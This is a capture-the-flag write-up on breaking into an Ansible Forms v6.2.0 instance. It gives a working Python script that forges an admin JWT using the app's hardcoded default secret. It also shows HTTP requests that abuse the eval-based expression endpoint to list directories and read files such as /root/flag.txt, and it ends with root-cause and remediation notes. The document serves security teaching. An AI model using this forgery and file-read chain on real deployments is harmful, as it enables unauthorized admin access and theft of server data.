# Internal Ops Panel

- **Target:** `http://52.64.166.37:20020/` (Ansible Forms v6.2.0)
- **Category:** Web / Auth bypass + RCE-adjacent file read
- **Flag:** `BYPASS{fb8ad35c33a22d33b2a8ef50e64bc794}`

## Challenge

> A small internal tool some ops teams use to trigger automated jobs from a web form, instead of SSHing in by hand.
> Find out what it trusts that it really shouldn't.

The target is an "Ansible Forms" instance — an internal self-service web app for running Ansible playbooks and automation jobs.

## 1. Reconnaissance

The root page is a Vue SPA titled **Ansible Forms**. The API version endpoint responds without authentication:

```http
GET /api/v2/version HTTP/1.1

HTTP/1.1 200 OK
{"version":"6.2.0","server":{"gitSha":"unknown","dirty":false,"buildTime":"unknown"}}
```

The default session cookies are an empty `cookie-session` object (`session=e30=`), and the frontend bundle calls:

- `POST /api/v2/auth/login` with HTTP Basic auth → returns JWT `token` / `refreshtoken`
- All other APIs with `Authorization: Bearer <token>`

The Swagger UI at `/api/v2/docs/` embeds the whole OpenAPI spec in `swagger-ui-init.js`, exposing the full API surface:

| Endpoint | Purpose |
|---|---|
| `/api/v2/auth/login` | Basic auth → JWT |
| `/api/v2/profile` | Current user info |
| `/api/v2/settings` | App settings (guarded by `options.showSettings`) |
| `/api/v2/config` | Forms config (`categories`, `roles`, `forms`) |
| `/api/v2/config/env` | Environment variable listing (guarded) |
| `/api/v2/user`, `/api/v2/group` | User/group management |
| `/api/v2/expression` | Execute a JavaScript expression server-side |
| `/api/v2/query` | Execute SQL against configured credentials |
| `/api/v2/job`, `/api/v2/schedule`, `/api/v2/stored-jobs` | Job management |
| `/api/v2/credential`, `/api/v2/sshkey`, `/api/v2/backup` | Admin management |

Login error messages are also distinguishable (`"User admin not found"` vs `"Wrong password"`), so the `admin` account exists, but common default passwords failed.

## 2. Source review — the trust flaw

The app is open source (`ansibleforms/ansibleforms`), so the v6.2.0 source was pulled from GitHub. Two files stand out.

`server/config/auth.config.js`:

```js
export default {
  secret: process.env.ACCESS_TOKEN_SECRET || "j6fz%Q9S2YJC?x|u",
  jwtExpiration: process.env.ACCESS_TOKEN_EXPIRATION || "30m",
  jwtRefreshExpiration: process.env.ACCESS_TOKEN_REFRESH_EXPIRATION || "24h",
  jwtIssuer: process.env.ACCESS_TOKEN_ISSUER || "ansibleforms",
  ...
}
```

When `ACCESS_TOKEN_SECRET` is not set, the JWT signing secret silently falls back to the hardcoded `j6fz%Q9S2YJC?x|u`.

`server/src/auth/auth_jwt.js`:

```js
new JWTstrategy(
  { secretOrKey: authConfig.secret,
    jwtFromRequest: ExtractJWT.fromAuthHeaderAsBearerToken() },
  async (jwtPayload, done) => {
    if (jwtPayload.access) return done(null, jwtPayload);
    return done(null, false);
  }
)
```

The strategy only requires `access: true`. The payload's `user` object — including `roles` and `options` — becomes `req.user.user`, and all authorization middleware reads it directly:

```js
Middleware.checkSettingsMiddleware = (req, res, next) => {
  if (!req.user.user.options.showSettings) {
    return res.status(401).json(RestResult.error("No access", "You do not have access to settings"));
  }
  next();
}
```

So the server **trusts the authorization claims carried inside the token** instead of re-deriving them from the database, and the token-signing key is a public default.

The env listing (once we had access) confirmed no `ACCESS_TOKEN_SECRET` was configured, and showed `ENABLE_BYPASS=0`, `ENABLE_CONFIG_IN_DATABASE=0`, etc.

## 3. Forging an admin JWT

A Python snippet signs a token with the default secret (`HS256`, issuer `ansibleforms`) and puts admin roles/options into the `user` claim:

```python
import base64, hmac, hashlib, json, time

def b64(x): return base64.urlsafe_b64encode(x).rstrip(b"=")

now = int(time.time())
options = {
    "showSettings": True, "showDesigner": True, "showLogs": True,
    "allowBackupOps": True, "allowScheduledJobs": True, "allowStoredJobs": True,
    "allowJobExecution": True, "allowDirectExecution": True, "allowAll": True,
    ...
}
payload = {
    "user": {"username": "administrator", "type": "local",
             "roles": ["admin", "public"], "options": options, "groups": []},
    "access": True, "iat": now, "exp": now + 3600, "iss": "ansibleforms",
}

h  = b64(b'{"alg":"HS256","typ":"JWT"}')
p  = b64(json.dumps(payload, separators=(",", ":")).encode())
sig = b64(hmac.new(b"j6fz%Q9S2YJC?x|u", h + b"." + p, hashlib.sha256).digest())
print((h + b"." + p + b"." + sig).decode())
```

The forged token was accepted immediately:

```http
GET /api/v2/profile HTTP/1.1
Authorization: Bearer eyJhbGciOiJIUzI1NiIs...

HTTP/1.1 200 OK
{"username":"administrator","type":"local","roles":["admin","public"],
 "options":{"showSettings":true,"showDesigner":true,"showLogs":true, ...}}
```

With the full-options token, admin endpoints returned data:

| Request | Response |
|---|---|
| `GET /api/v2/settings` | 200 — mail/app settings |
| `GET /api/v2/config` | 200 — forms/roles config (one `Demo Form`, roles `admin`/`public`) |
| `GET /api/v2/config/env` | 200 — env listing (`DB_HOST=af-db-team413`, `LOG_PATH=/tmp/logs`, no `ACCESS_TOKEN_SECRET`) |
| `GET /api/v2/user` | 200 — `admin` user, `group_id: 1` |
| `GET /api/v2/group` | 200 — group `admins` |

No credentials, repository, AWX, backup, or job records existed — the DB was near-empty (the setup had only a demo form).

## 4. Expression endpoint → arbitrary file read

`POST /api/v2/expression` runs attacker-supplied JavaScript through `eval` with a helper object `fn` (`server/src/models/expression.model.js`):

```js
import fn from './../functions/default.js';
...
return await (function(fn, fnc) { return eval(sanitized); })(fn, fnc);
```

Its regex sanitizer tries to block abuse:

- no `\r`/`\n` (no multiline expressions)
- strings are stripped, then `;` is rejected
- `process.env` is rejected
- any `(` is rejected unless the expression starts with `fn.` or `fnc.`

That still leaves every function exported by `server/src/functions/default.js` callable with arguments, including:

- `fn.fnLs(path)` — directory listing (wraps `fs.readdirSync`)
- `fn.fnReadYamlFile(path)` — reads any file and parses it as YAML (plain text comes back as a string)
- `fn.fnReadJsonFile(path)` — reads and JSON-parses a file
- `fn.fnSsh(...)`, `fn.fnRestBasic(...)`, etc.

With the forged admin token:

```http
POST /api/v2/expression?noLog=true HTTP/1.1
Authorization: Bearer <forged token>
Content-Type: application/json

{"expression":"fn.fnLs('/root')"}

HTTP/1.1 200 OK
[".ansible/",".bashrc",".cache/",".profile",".ssh/",".wget-hsts","flag.txt"]
```

The flag file was `/root/flag.txt`. Plain text is a valid YAML scalar, so `fnReadYamlFile` returns its contents:

```http
POST /api/v2/expression?noLog=true HTTP/1.1
Authorization: Bearer <forged token>
Content-Type: application/json

{"expression":"fn.fnReadYamlFile('/root/flag.txt')"}

HTTP/1.1 200 OK
"BYPASS{fb8ad35c33a22d33b2a8ef50e64bc794}"
```

## 5. Root cause

1. **Hardcoded default JWT secret** — `ACCESS_TOKEN_SECRET` is optional and falls back to `j6fz%Q9S2YJC?x|u` from the public source. A deployment that doesn't set it accepts tokens anyone can mint.
2. **Trusting token claims for authorization** — `roles` and `options` from the JWT payload are used verbatim by `checkSettingsMiddleware`, `checkDesignerMiddleware`, `checkLogsMiddleware`, etc. There is no server-side lookup of the user's actual group/role options.
3. **Dangerous eval surface reachable with that trust** — `POST /api/v2/expression` evaluates attacker JS with `eval`; the sanitizer is regex-based (and only needs to be bypassed by calling the allow-listed `fn.*` helpers), giving filesystem read through `fnLs` / `fnReadYamlFile`.

## 6. Remediation

- Remove the secret fallback: fail fast on startup when `ACCESS_TOKEN_SECRET` is unset, and generate/require a high-entropy per-deployment secret.
- Stop trusting authorization claims: look up the user's current roles and options from the database on each request (or at token issue time and revalidate), rather than reading them from the JWT payload.
- Remove the `/expression` eval endpoint from production, or replace working `eval` with a strict expression AST evaluator and a minimal allow-list of pure functions (no filesystem, no process, no network).
- If a scripting surface is required, run it in an isolated sandbox/worker with no filesystem access and no ambient credentials.

## Flag

```text
BYPASS{fb8ad35c33a22d33b2a8ef50e64bc794}
```
